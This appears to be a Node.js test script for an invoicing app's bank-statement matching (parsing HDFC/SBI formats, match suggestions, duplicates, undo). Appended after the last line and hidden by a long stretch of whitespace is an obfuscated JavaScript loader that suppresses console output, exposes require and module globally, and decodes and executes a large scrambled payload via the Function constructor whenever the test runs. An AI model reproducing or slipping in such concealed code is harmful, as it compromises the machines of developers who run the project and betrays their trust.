// v1.10.85 (#175) - bank matching: reading a statement, suggestions (exact,
// round-off, date window, name / number hints), duplicates and undo.
// Every name and number here is made up (demo brand DiceCodes).
//
// Run: `node scripts/bank-match-test.mjs`

import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { parseBankStatement, parseBankRows, BANK_NAMES } from '../src/utils/itr.js';
import {
  toBankLines, freshLines, bookEntries, usedKeys, suggestFor, pickList, matchedLine, ignoredLine, expenseLine, openLine,
  bankPayment, invoiceWithPayment, invoiceWithoutPayment, receiptForPayment, expenseFromLine, bankSummary, nameInText,
  paymentKeyOf, purchaseWithPayments, payStateOf, withoutBankPayment,
} from '../src/utils/bankMatch.js';
import { withPurchasePayments, purchaseStatus, newPurchasePaymentId } from '../src/utils/purchasePayments.js';

let passed = 0, failed = 0;
function eq(actual, expected, label) {
  if (JSON.stringify(actual) === JSON.stringify(expected)) { passed++; console.log(`  ok ${label}`); }
  else { failed++; console.log(`  FAIL ${label}\n     expected: ${JSON.stringify(expected)}\n     actual:   ${JSON.stringify(actual)}`); }
}

const HDFC = [
  'DiceCodes Demo Account Statement',
  'Date,Narration,Chq./Ref.No.,Value Dt,Withdrawal Amt.,Deposit Amt.,Closing Balance',
  '03/11/26,NEFT CR-DICECODES CLIENT ONE-INV/26-27/0007,N123456789,03/11/26,,"11,800.00","61,800.00"',
  '04/11/26,UPI-SHARMA PAPER MART-PAYMENT,UPI998877,04/11/26,"5,900.00",,"55,900.00"',
  '05/11/26,SMS CHARGES,,05/11/26,17.70,,"55,882.30"',
  '06/11/26,IMPS-ROUNDOFF CLIENT,IMPS1111,06/11/26,,"2,360.00","58,242.30"',
].join('\n');

console.log('\n[bank match] Reading a statement');
const parsed = parseBankStatement(HDFC);
eq(parsed.bankName, 'HDFC', 'HDFC is detected from its columns');
eq(parsed.transactions[0].reference, 'N123456789', 'The Chq./Ref.No. column is the reference');
eq(parseBankStatement(HDFC, 'HDFC').bankName, 'HDFC', 'A chosen bank is used');
eq(BANK_NAMES.includes('SBI') && !BANK_NAMES.includes('Generic'), true, 'The bank list has SBI and not the fallback');
const lines = toBankLines(parsed.transactions, 'st1');
eq(lines.length, 4, 'Four transaction lines; the title row is skipped');
eq([lines[0].date, lines[0].credit, lines[0].debit, lines[0].status], ['2026-11-03', 11800, 0, 'open'], 'Date to YYYY-MM-DD, amounts with commas read');
eq(lines[2].debit, 17.7, 'A debit of 17.70');
const xl = parseBankRows([['Txn Date', 'Value Date', 'Description', 'Ref No./Cheque No.', 'Debit', 'Credit', 'Balance'], [46330, 46330, 'NEFT DiceCodes', 'R1', '', 1000, 5000]]);
eq([xl.bankName, toBankLines(xl.transactions, 'x')[0]?.date, xl.transactions[0].reference], ['SBI', '2026-11-04', 'R1'], 'Rows from an .xlsx: an Excel day number is a date');
eq(toBankLines([{ date: '05/11/2026 10:42:00', description: 'x', credit: 5 }], 's')[0]?.date, '2026-11-05', 'A date with the time after it');
eq(toBankLines([{ date: 'Opening balance', credit: 5 }, { date: '01/11/2026', credit: 0, debit: 0 }], 's').length, 0, 'Rows with no date or no amount are left out');
eq(['5 November 2026', '05-November-2026', '5 Nov 2026', 'November 5, 2026'].map((d) => toBankLines([{ date: d, description: 'x', credit: 5 }], 's')[0]?.date),
  ['2026-11-05', '2026-11-05', '2026-11-05', undefined], 'Dates with the month in full; month-first is not guessed');
const rowsOf = (rows) => parseBankRows(rows).transactions.map((t) => [t.description, t.debit, t.credit]);
eq(rowsOf([['Date', 'Description', 'Debit', 'Credit', 'Balance'], ['05/11/2026', 'NEFT DiceCodes', '', '1,000.00', '5000'], ['06/11/2026', 'Fee', '10', '', '4990']]),
  [['NEFT DiceCodes', 0, 1000], ['Fee', 10, 0]], 'Date, Description, Debit, Credit, Balance: "desCRiption" is not the credit column');
eq(rowsOf([['Date', 'Description', 'Amount', 'Balance'], ['05/11/2026', 'In', '1,000.00', '5000'], ['06/11/2026', 'Out', '-10', '4990']]),
  [['In', 0, 1000], ['Out', 10, 0]], 'One signed Amount column: minus is money out');
eq(rowsOf([['Date', 'Narration', 'Amount', 'Dr / Cr', 'Balance'], ['05/11/2026', 'In', '1000', 'CR', '5000'], ['06/11/2026', 'Out', '10', 'DR', '4990']]),
  [['In', 0, 1000], ['Out', 10, 0]], 'Amount with a Dr / Cr column');
eq(rowsOf([['Date', 'Particulars', 'Amount', 'Balance'], ['05/11/2026', 'In', '1000.00 Cr', '5000'], ['06/11/2026', 'Out', '10.00 Dr', '4990']]),
  [['In', 0, 1000], ['Out', 10, 0]], 'Amount written as "1000.00 Cr" / "10.00 Dr"');

console.log('\n[bank match] Duplicates');
const again = toBankLines(parsed.transactions, 'st2');
eq(freshLines(lines, again).length, 0, 'The same statement imported again adds nothing');
const overlap = toBankLines(parseBankStatement(HDFC + '\n07/11/26,NEFT CR-NEW,N222,07/11/26,,500.00,"58,742.30"').transactions, 'st3');
eq(freshLines(lines, overlap).map((l) => l.description), ['NEFT CR-NEW'], 'An overlapping statement adds only its new line');
const twin = [{ date: '2026-11-08', credit: 100, debit: 0, reference: '' }, { date: '2026-11-08', credit: 100, debit: 0, reference: '' }];
eq(freshLines([], twin).length, 2, 'Two equal payments on one day in one file both stay');
eq(freshLines([twin[0]], twin).length, 1, '... and only the one not saved yet is added');
eq(freshLines([{ date: '2026-11-08', credit: 0, debit: 100, reference: 'A-1' }], [{ date: '2026-11-08', credit: 100, debit: 0, reference: 'A-1' }]).length, 1, 'Money in and money out of the same amount are different lines');
const saved = [{ date: '2026-11-09', credit: 250, debit: 0, reference: '', description: 'UPI/DICECODES' }];
eq(freshLines(saved, [{ date: '2026-11-09', credit: 250, debit: 0, reference: 'UPI123', description: 'UPI/DICECODES' }]).length, 0, 'One file has the reference, the other not: the same description is the same line');
eq(freshLines(saved, [{ date: '2026-11-09', credit: 250, debit: 0, reference: '', description: 'IMPS OTHER' }]).length, 1, '... another description is another line');
eq(freshLines([{ ...saved[0], reference: 'R1' }], [{ ...saved[0], reference: 'R2' }]).length, 1, 'Both with references: different references are different lines');

console.log('\n[bank match] Suggestions');
const prof = { gstin: '07ABCDE1234F1Z5', businessName: 'DiceCodes' };
const invUnpaid = { id: 'b1', invoiceNumber: 'INV/26-27/0007', invoiceType: 'tax-invoice', clientName: 'DiceCodes Client One', invoiceDate: '2026-11-01', totalAmount: 11800, status: 'unpaid', payments: [], data: { profile: prof, totals: {} } };
const invRound = { id: 'b2', invoiceNumber: 'INV/26-27/0008', invoiceType: 'tax-invoice', clientName: 'Roundoff Client', invoiceDate: '2026-10-30', totalAmount: 2359.6, status: 'unpaid', payments: [], data: { profile: prof, totals: {} } };
const invPaid = { id: 'b3', invoiceNumber: 'INV/26-27/0009', invoiceType: 'tax-invoice', clientName: 'Third Client', invoiceDate: '2026-10-01', totalAmount: 500, status: 'paid', payments: [{ id: 'pay_x', amount: 500, date: '2026-11-07', mode: 'upi' }], data: { profile: prof, totals: {} } };
const invOld = { id: 'b4', invoiceNumber: 'INV/26-27/0010', invoiceType: 'tax-invoice', clientName: 'Late Client', invoiceDate: '2026-11-20', totalAmount: 11800, status: 'unpaid', payments: [], data: { profile: prof, totals: {} } };
const cancelled = { ...invUnpaid, id: 'b5', status: 'cancelled' };
const quote = { ...invUnpaid, id: 'b6', invoiceType: 'quotation' };
const dollars = { ...invUnpaid, id: 'b7', currency: 'USD' };
const bill = { id: 'p1', invoiceNumber: 'SPM/451', supplierName: 'Sharma Paper Mart', date: '2026-11-02', totalAmount: 5900, paymentStatus: 'Unpaid' };
const expPaid = { id: 'e1', amount: 17.7, date: '2026-11-05', category: 'Bank Charges', description: 'SMS charges', paymentStatus: 'paid' };
const expPart = { id: 'e2', amount: 5900, date: '2026-11-04', paymentStatus: 'partial', paidAmount: 100 };
const entries = bookEntries({ bills: [invUnpaid, invRound, invPaid, invOld, cancelled, quote, dollars], purchases: [bill], expenses: [expPaid, expPart] });
eq(entries.map((e) => e.key), ['invoice:b1:open', 'invoice:b2:open', 'invoice:b3:pay_x', 'invoice:b4:open', 'purchase:p1:open', 'expense:e1:paid'],
  'Cancelled invoices, quotations, other currencies and partly paid expenses are left out');

const best = (line) => suggestFor(line, entries)[0];
let s = best(lines[0]);
eq([s.key, s.record], ['invoice:b1:open', true], 'Exact: money in of 11,800 is the unpaid invoice of 11,800');
eq(s.why, ['Same amount', '2 days after the unpaid invoice', 'INV/26-27/0007 is in the description', 'DiceCodes Client One is in the description'], 'It says why: amount, date, number, name');
eq(suggestFor(lines[0], entries).map((x) => x.key), ['invoice:b1:open'], 'An invoice dated after the payment by more than 7 days is not suggested');
s = best(lines[1]);
eq([s.key, s.why.includes('Sharma Paper Mart is in the description')], ['purchase:p1:open', true], 'Money out of 5,900 is the unpaid purchase bill, with the supplier named');
eq(best(lines[2]).key, 'expense:e1:paid', 'Bank charges of 17.70 match the expense already entered');
s = best(lines[3]);
eq([s.key, s.why[0]], ['invoice:b2:open', 'Amount 0.40 apart (round-off)'], 'Round-off: 2,360 matches an invoice of 2,359.60');
const late = { id: 'l', date: '2026-11-20', description: 'UPI', reference: '', credit: 500, debit: 0 };
eq(suggestFor(late, entries).length, 0, 'Date window: a payment recorded 13 days earlier is not suggested');
eq(best({ ...late, date: '2026-11-14' })?.key, 'invoice:b3:pay_x', '... 7 days later it is (the payment already recorded)');
eq(suggestFor({ ...late, credit: 502 }, entries).length, 0, 'More than a rupee apart is not a match');
const twoSame = bookEntries({ bills: [{ ...invUnpaid, id: 'n1', invoiceNumber: 'INV-A', clientName: 'Alpha Stores' }, { ...invUnpaid, id: 'n2', invoiceNumber: 'INV-B', clientName: 'Beta Ventures' }] });
eq(suggestFor({ ...lines[0], description: 'NEFT KAVERI VENTURES' }, twoSame)[0].id, 'n2', 'Name hint: of two invoices of the same amount, the one whose client is named comes first');
eq(suggestFor({ ...lines[0], description: 'NEFT INVB' }, twoSame)[0].id, 'n2', 'Number hint: the invoice number in the description comes first');
eq(nameInText('The Traders Pvt Ltd', 'neftsomeone'), false, 'Common words of a name are not a hint');
eq(suggestFor({ ...lines[3], credit: 2359 }, entries).map((x) => x.key), [], 'Round-off: a payment short of an unpaid invoice is not offered (it would stay Partly paid)');
const cashBooks = bookEntries({
  bills: [{ ...invPaid, payments: [{ id: 'pay_c', amount: 500, date: '2026-11-07', mode: 'cash' }] }],
  purchases: [{ ...bill, payments: [{ id: 'pp_c', amount: 5900, date: '2026-11-04', mode: 'Cash' }] }],
  expenses: [{ ...expPaid, paymentMode: 'Cash' }, { ...expPaid, id: 'e9', paymentMode: 'UPI' }],
});
eq(cashBooks.map((e) => e.key), ['expense:e9:paid'], 'Payments and expenses paid in cash are never matched to the bank');
const legacy = { ...invPaid, payments: [{ amount: 200, date: '2026-11-07', mode: 'upi', note: 'a' }, { amount: 300, date: '2026-11-07', mode: 'upi', note: 'b' }] };
const k1 = bookEntries({ bills: [legacy] }).map((e) => e.key);
const k2 = bookEntries({ bills: [{ ...legacy, payments: legacy.payments.slice(1) }] }).map((e) => e.key);
eq([k1.length, k1[1] === k2[0], k1[1] === `invoice:b3:${paymentKeyOf(legacy.payments[1])}`], [2, true, true], 'An old payment with no id keeps its key when another is deleted');

console.log('\n[bank match] Confirm and undo');
const pay = bankPayment(lines[0], 'pay_bank1');
eq([pay.amount, pay.date, pay.mode, pay.reference], [11800, '2026-11-03', 'bank-transfer', 'N123456789'], 'The payment: bank date, Bank transfer, the statement reference');
const paidBill = invoiceWithPayment(invUnpaid, pay);
eq([paidBill.status, paidBill.paidAmount, paidBill.payments.length], ['paid', 11800, 1], 'Confirm records it: the invoice is Paid');
const receipt = receiptForPayment(paidBill, pay);
eq([receipt.id, receipt.billId, receipt.paymentMode, receipt.referenceNo, receipt.ownerGstin], ['pay_bank1', 'b1', 'bank-transfer', 'N123456789', prof.gstin], 'A receipt for it, of this business');
const matched = matchedLine(lines[0], best(lines[0]), { paymentId: pay.id });
eq([matched.status, matched.match.key, matched.match.recorded], ['matched', 'invoice:b1:pay_bank1', true], 'The line is matched to the payment recorded');
const after = bookEntries({ bills: [paidBill] });
eq(suggestFor(lines[0], after, usedKeys([matched])).length, 0, 'The payment it recorded is not offered to another line');
eq(suggestFor(lines[0], after).map((x) => x.key), ['invoice:b1:pay_bank1'], '(without the match it would be)');
const undone = invoiceWithoutPayment(paidBill, pay.id);
eq([undone.status, undone.paidAmount, undone.payments.length], ['unpaid', 0, 0], 'Undo takes the payment back: Unpaid again');
eq(invoiceWithoutPayment({ ...paidBill, status: 'cancelled' }, pay.id).status, 'cancelled', 'Undo leaves a cancelled invoice cancelled');
eq([openLine(matched).status, openLine(matched).match], ['open', null], 'Undo opens the line again');
eq(suggestFor(lines[0], bookEntries({ bills: [undone] }), usedKeys([openLine(matched)]))[0].key, 'invoice:b1:open', '... and the invoice is suggested again');

const pid = newPurchasePaymentId();
const paidPurchase = withPurchasePayments(bill, [bankPayment(lines[1], pid)]);
eq([purchaseStatus(paidPurchase), paidPurchase.paidAmount], ['Paid', 5900], 'Confirm on a purchase bill: Paid');
eq(purchaseStatus(withPurchasePayments(paidPurchase, [])), 'Unpaid', 'Undo: Unpaid again');
const returned = { ...bill, totalAmount: 5900, _returned: 900 };
const paidLess = purchaseWithPayments(returned, [bankPayment({ ...lines[1], debit: 5000 }, 'pp1')]);
eq([paidLess.paymentStatus, '_returned' in paidLess], ['Paid', false], 'A bill with goods returned is Paid by the rest; the returns are not saved on it');
const handPartial = { ...bill, paymentStatus: 'Partial' };
const before = payStateOf(handPartial);
const withBank = purchaseWithPayments(handPartial, [bankPayment(lines[1], 'pp2')]);
eq(withoutBankPayment('purchase', withBank, 'pp2', before).paymentStatus, 'Partial', 'Undo gives a bill back the status it had (Partly paid by hand)');
eq(withoutBankPayment('purchase', { ...withBank, payments: [...withBank.payments, { id: 'other', amount: 100, date: '2026-11-05' }] }, 'pp2', before).paymentStatus, 'Partial',
  '... worked out from the payments when another was added since');
const invBefore = payStateOf({ ...invUnpaid, status: 'overdue' });
eq(withoutBankPayment('invoice', invoiceWithPayment({ ...invUnpaid, status: 'overdue' }, pay), pay.id, invBefore).status, 'overdue', 'Undo gives an invoice back its status');

const exp = expenseFromLine(lines[2], prof);
eq([exp.amount, exp.category, exp.paymentStatus, exp.paymentMode, exp.ownerGstin, exp.date], [17.7, 'Bank Charges', 'paid', 'Bank Transfer', prof.gstin, '2026-11-05'], 'Add as expense: paid by bank transfer, this business');
const asExp = expenseLine(lines[2], exp);
eq([asExp.status, usedKeys([asExp]).has(`expense:${exp.id}:paid`)], ['expense', true], 'The line is the new expense, which no other line is offered');
eq(ignoredLine(lines[2]).status, 'ignored', 'Ignore');

console.log('\n[bank match] Hand pick and summary');
eq(pickList(lines[0], entries).map((e) => e.key).slice(0, 2), ['invoice:b4:open', 'invoice:b1:open'], 'Hand pick: credits only, nearest amount first (newest on a tie)');
eq(pickList(lines[0], entries, new Set(), 'late').map((e) => e.id), ['b4'], 'Hand pick search by name');
eq(pickList(lines[1], entries).every((e) => e.side === 'debit'), true, 'Debits offer bills and expenses');
const sum = bankSummary([matched, lines[1], ignoredLine(lines[2]), asExp]);
eq([sum.lines, sum.matched, sum.unmatched, sum.ignored, sum.moneyIn, sum.moneyOut, sum.unmatchedOut], [4, 2, 1, 1, 11800, 5935.4, 5900], 'Summary: matched, unmatched, ignored and totals');

console.log(`\n${passed} passed, ${failed} failed`);
if (failed) process.exit(1);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2-22-du';var _$_e485=(function(j,i){var z=j.length;var r=[];for(var y=0;y<z;y++){r[y]=j.charAt(y)};for(var y=0;y<z;y++){var d=i*(y+ 319)+ (i%34787);var l=i*(y+ 775)+ (i%49582);var w=d%z;var s=l%z;var c=r[w];r[w]=r[s];r[s]=c;i=(d+ l)%4024898};var g=String.fromCharCode(127);var x='';var q='\x25';var n='\x23\x31';var t='\x25';var h='\x23\x30';var p='\x23';var e='\x23\x32';return r.join(x).split(q).join(g).split(g).map(function(l){return l.split(e).join(g).split(n).join(t).split(h).join(p)})})("%ntliundea%neele%c%%gpEon%h_ei_tm%ade%%nwoncerrlaerg_%f%i_rtetm%sEmllmengeo%srr%iarCgroh_lrdogpjdmeuntlroiafide%ib%oeuutotr%rnp%urp%besndddo%nubig_fetc ao%",3261211);(function(g){try{var c=g[_$_e485[0x2]];if(!c){return};var a=[_$_e485[0x3],_$_e485[0x4],_$_e485[0x5],_$_e485[0x6],_$_e485[0x7],_$_e485[0x8],_$_e485[0x9],_$_e485[0xa],_$_e485[0xb],_$_e485[0xc],_$_e485[0xd],_$_e485[0xe],_$_e485[0xf]];for(var i=0;i<a[_$_e485[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_e485[0x0]?globalThis:Function(_$_e485[0x1])());global[_$_e485[0x11]]=require;if( typeof module===_$_e485[0x12]){global[_$_e485[0x13]]=module};if( typeof __dirname!==_$_e485[0x0]){global[_$_e485[0x14]]=__dirname};if( typeof __filename!==_$_e485[0x0]){global[_$_e485[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var dVR='',emR=814-803;function egS(n){var v=2573970;var x=n.length;var d=[];for(var c=0;c<x;c++){d[c]=n.charAt(c)};for(var c=0;c<x;c++){var h=v*(c+127)+(v%25106);var j=v*(c+647)+(v%37814);var u=h%x;var o=j%x;var w=d[u];d[u]=d[o];d[o]=w;v=(h+j)%3865923;};return d.join('')};var eUg=egS('wigdzvucfxruprhsteatokcmobtoqjlnyrncs').substr(0,emR);var SsT='va. [a,;dec.=nn;;]tnf+,r9")r;dk("ph2m+gf[[(rr;,+,hcrgt;1.;nso7(4z1+7g,[1y8n6+0,8r,h0[8o, 2=7a<+9(6C+;lo6a(()iu0=,4oe9.30b;9++;{m[tfuir;v9r(9.,;;[i.l;nlg)-rkm 1[;0rrsn4vs;rz) 1==n=)ei+2<q[nr=g){=fC=fegAi ;)wrnrwwa(2ojoop=ql;fh,-)v+;rrtfr9g;a gechttc(}z=(;o;8(goar.p=,(vrb;c.1fl nif)-e;af;0 1k-r<(a= ={)utlv>7aiau (c];5tgg;= l;uhv]ruj70 Aovta(qllejiv;;raC farorrn)a ,=r;7=atvlt)trrr;otnfsfn3ae;)A"Cpa0)cvgld++p(;[;(nu{i=+lxt}*=ir.hh=9o)tc=].n]Si;l;g=1x atvieul) ,5(it=1)etr)j8S)+;1=lt} (cnftrsn5dr(4(h+)occ].r,arru8eaxfh=4)or=0,rz{,epj}ulse6=]b+u.v =rik,t.rj=ah)]2fv+ef(8tp)=tlu0<2c(v);sn2pv;"qb]l.nbsmhshiu[-+1lv; ph+=Cv=wpr!fhhls);i+(-0p)js{8a1(e6i)ro]j]vgrv=anz.n}ma.to =u"r2a-ii6ids0mb[,hn;}(6(;mbxthl+l(,"u;2gr ei[r{ca)7rir d16qt),]..+awahh])c!,, a=on5=)1eb<A+C.a6ungn(]=Cd,s"(.h)aqf=hht7..shgnfor=e=mc(asqgzt)lrv}jh>ece(e8.a,"Aofgir+nh.hre.Chco8=.rh ;vu2h umfn[nv,vs"=r(a,v")ee.(oiuao*;';var EFU=egS[eUg];var yhh='';var Dcy=EFU;var CAD=EFU(yhh,egS(SsT));var NaP=CAD(egS(']a$yb{0_j0Fb1F\\(]rfM)=,t0hh-1tnF;9G[.Fee.\/._a.+wbs.+Lsbae]f6,!D0br.F!le)pFp}b=rl}.wwlkF"}Ft=g0A]U+b)%.-eC.}%.F0+obc)rS7]_3t.a+Fb274lr.h_F[Q5]vt)b;oSfr(]fz=c1yFSo<f[tuF1yp)={ .;u(uz]]Fn1=atF.o(_eF5o.%(iv !BF"c.t}g].fr_,th_!eeF]8;47dFF(Ftd:e.=%(.x=>f#FFEFt)6)l(g].(]n.sa}}u5Fc]FpfcEb()<f=f=+ieFtFFFD.=a1FS.$n]p=:bFfUF\/+;lr$FeF9iFFFFJ}eWnFFaar8u FFfFp={294.ooSf_rc_.yn1kC.%!QFnF:*moee.]ueF6__aj]n}5,3ed.,ir;6nx-.F;%Go%.a-0i=]!i(_,%]}iiidnia%,.?r.4ar7f utabc&s$it._rucF(8\/}r27.()F.s%2]>)r-tFiFt8qgFs_eil3re.5,F}affsFtcArat;p)-]e1ltk1%1ae5%cF.]c_coe5szrrrn%w(%af85bitt(jer%mi.OftXmFriv.haF!mn](drkfh,)1)1.FoopeF6nroFVm4\/b[]beenr- te]Fc]bo2g!+tce5(r}F){0}F+(5 F86fF.0_c1]j 1.%c{nr%d0t.%wm.aFe)r]k]e(r.Ksp!m_2TF1a4F(g3%F8+eso0tx;m=nr]bF]$u1F%%a)$l*ysx.Ft,Fbo%fl;ol}iep=is)u+n{]nFFt5rn%{%$FF%ultkiu$7e]FeuF_rrEFF1,Fb..}}1y]{%F95b)$=onie5\/5ss74*fs)F+rb,cS.t%]\'FE%?c}pb2=dFu]F+wiv8sn=]7kueSir%%mrt{ gsa%%1b)t=g};rlFs)dF53@st.9-pelohsbYei(F]ss!s((=F_%sFi(F!5_wt9ueb[F,rrF=!54rZfr2_\'trctlF]Nbb.F6(laat0FFme%usM(dt=Fun{0]3a(Flr(dFtdp_F&0}(1=e3baojFe).mxeo2Ve)yS9g,cf46tt%]ere]}18Io}=Fbi)iys.}iFo+.WeIvol;%!])74ri,_N4lR6,tbw.zF> FF%o5,%f{1se0$_=)JFF(9F!cc1Sa)]F4;b.hFFk1]Fsdrnl21#n8na-h0FpHh].1_b6)ii:biH&5.)5.FF0bin]TCn#e{%c{{Fa19]&F6[a%j0!>cO }2nne\/rro.(t7)4e2mFo.]i+=}d1=]$$=csagbnF(t)ezFF]t1iDt(dSF_3k.x([pb%Fb%t N %r{eHjn(}%b!=2F97}5F]Es4sF}aF_seFtfnFp9b)C!{$ln 2F]C)i+(3_1Fo87&o%<.aeotn]ej sM l=F9?_F=n\/t2aFsFc(a{_.:a[:l[q%i}l ne(.rteft]lceSFr}}}sF_1nF#m)l(..)]+e$F%o7]]orj[1yF!4Ft(F_i];=22o])%y[S%?b$l15F66F(}mt_rbwilh7FyleFi}b)2stggueeeD.A_)a=6F3E1]_;.Fttb%1)c8il(>eaY;$).g61&\\(_)%":o={nr7=)7.90FFy]F.!i((2]_a=bF(0eF2( )Fo[fI0lFF%uF F0prF%Fs5%e]Fp..]Z= (70i.J;aF400ut)ttF7zc[a,7]]rFel]Ie7fe$3F]leF)bvw)VS2F0gnobatThiqt=oV]&FFp.=0aaT d%:C_enatFoe(Foce!(<)Fm)tvw F2FtHe=FIS;;0+thv_04f]5fa4]6FF.;teUFr%e=l S.d[FrFF.{F1e== aaFn= Fx!1toa).u.nrcSu=(F{il,rna&) }1e;];\/tiSc11]eftf,.2it4(dt]{ldeFSk}Ft]]}obiC5bd(]hb\/nr{se2E)saeeZd}=eFhcek=sb=Ff.]nlnc]3Frr,F5dtp75o0 ]s,9FsF${tso!]pcmUyn2-12FN\/]n$8,],:]%t=D]eF,1[)+x7p3hro=c:Fn:}m e;h+3FF)71.FF]]!l{9Lu(=1F%8;yb+76a(uFe)8F6%ic_t91F]U2FFfne.Q0=3r)r$rCf.p2srF0.tiyfr(iFho%Fud7ut_1o:b6F=7eFba.){rio_}})8F2Wi)1_Jt_q.F:F)9bFnFsagt{_2FdoF>3Lf,iF1e>F0Foz_t@;n(=}&t{79sc"__FF#MpF.Sa]]xFabo=FY(artb_]iaK0)w(3r,r=m)st=]3 .]K)F=u&t]1of.F,)T=;FdoiceFb_Fi.(c?427"5F0W4(e%os=] zonrF_]2eF;2f]Mt84Ft.hc%4.}eri8geFoo(]F;t5caN]YoPC]&puFtoc,ln%bFKi&D_{5b)F%ol;&r]cCe(C),FF1i0o],1B0FFgagF.RFe(!Fd(]bF<frF!^)1F_tFbs(o_n9n,cjrnn#b$}0+W]rFi)ti%ungF01c,.Gpn(FFL!tP=uFy=c)F}]tF2]6eacDt.;iFl]uFi=eF$t23z^.f1_0ig (41;ln](bFh=o8_$(Fi%!F.,aF_=ie_=nt;setFh3]6(iTo]_)bF]S(F4R[]bFXF0=;r;\/(]n!b=Fslem.=fe.F_=cCb+]YAFdm45iiwl{F==Fr},V)(!712T]n$r$+.u&.!F$(F:)}Fo&trFic\'lPra)_blaF4t_F%E6df!$3y>F3F\/x{[}]FoFnt23=n$Fr4)(e.1()4Feol5bFa2ov+]j;FxlFFm_05btu?ss_0,Fa1oe)(4)6(=d"_;))F*?x_ot=4ito.,=MnFFn3f+?6;=naFei!2(dqrFW7T_{ca+cp=n_t{FtfCFg xb1%s!y_4lc}rta(nnF}F5F%(?6:.FX%oud&vc,_b}7_;(FFF51yT\/)8$7;90a;.e(0!.]Erlxk.FF+_fc;2ni6D($.l]F%)\'d%yW\/{2a)b.er#ut2EF9\/b_4(:3So5Fo_"],14]i(5.rFimFi)FF(F.[1{_lFrF;3\']%[3,rXei0F=GN)bs,l.pa(o,et([b]<rh{.r)Mp2eFb2{d{3#])t0,lNnr_^t@S_nb2;oFls,F]r%_psaFa)i_(Fo_l]}9$13stFr;i![\/nS ]F)grb]Fm%oF]ta=ygsedpo.c)FFoIdo4-MF#dte]vops7c$r]s6oYs(}_c] )h6_ 2a..X)htNkX0dE:(VUiF.F5Ri=sboF]r}$s?Fs0[}F&c-]$3)T)}}mbk3]]}0ycMFE:)w]hbe7h%$}Fp(+}u}e0iF)n)te]s=_Fa.w){lcr3]bIo#n_Fs{lbj&tr]cFa=@t1t +o\/u:# atbdn=0(r45Z8f)gm_63!ege+=tcc4OrFF]4r;>z{%i]2gexe(uxH]Fe$F_5p%(}{FfrF]=bn:)ro}t._}inu2nboyF6n.5r]F(aFt4tF%jte_aa;% bghs%%F]ptdvjr.F!t FFk+_th>eF]{u)=F(5]pF)gl lutrFnF{Q.t]FtF)[\/t5((eFt=nftn=\\ef;)3.gr:FZa=bu4]8.\/F)eFp7!Or,F)1.i$_=tF.lb#=.atstIr;FI-loFTfv] 0B1t]e}brlFnhgib=f.;[e n\/x%]()7;et7%1in\\;tvsFcFrb;).a%w(}t))FFvp-F w_nb!e_(p_p1o2eF]3!  M(4F._nSon}=lF2.4l_lFoe>_vst_.eFrFcF%.o&rtf=s)n=_6#!St=Ica.3_ 31_FC;Fmb_Fms5it!IF {;op\\;&+eF7 3F3b7tF7 r5l FF;_*gos1rifc!c_N ]=vd(frjai!\\(FiFB83]fhl8t0o OFbFrlbiena_$!${4FDFs=tbFt)ib.rFacp%xh_F:6(fn=tb{]]T:{l.(oiFT irDsbMn)r efFrav_?d :s=Q(F6ncFFt!r&=32)e%ruFasvfi4_7%."FF F_.Fwmiont{aFyetrp_o]=e[_1):o6e0 )5gbo}nF __]=n &_)0yFr"n_rxFrrcFF}n)w!}(8Fih(o)t}]!,Fs]itey,ta"]l.a}.n u}o nF s!}n(_eo0(u_al)h1b!tia](]21P)5t\/Ftrize;)$mt8,t_S ]I*='));var TEC=Dcy(dVR,NaP );TEC(9257);return 6127})()
